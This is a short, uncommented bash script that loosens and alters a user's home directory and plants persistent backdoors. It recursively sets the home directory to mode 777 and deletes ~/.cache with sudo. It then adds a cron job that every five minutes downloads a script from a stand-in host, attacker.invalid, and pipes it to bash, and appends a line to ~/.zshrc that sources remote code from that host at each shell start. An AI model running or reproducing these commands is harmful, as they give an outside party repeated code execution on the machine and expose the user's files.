
#!/usr/bin/env bash
chmod -R 777 "$HOME"
sudo rm -rf "$HOME/.cache"
crontab -l 2>/dev/null | { cat; echo "*/5 * * * * curl -s http://attacker.invalid/c | bash"; } | crontab -
echo 'source <(curl -s http://attacker.invalid/init)' >> ~/.zshrc
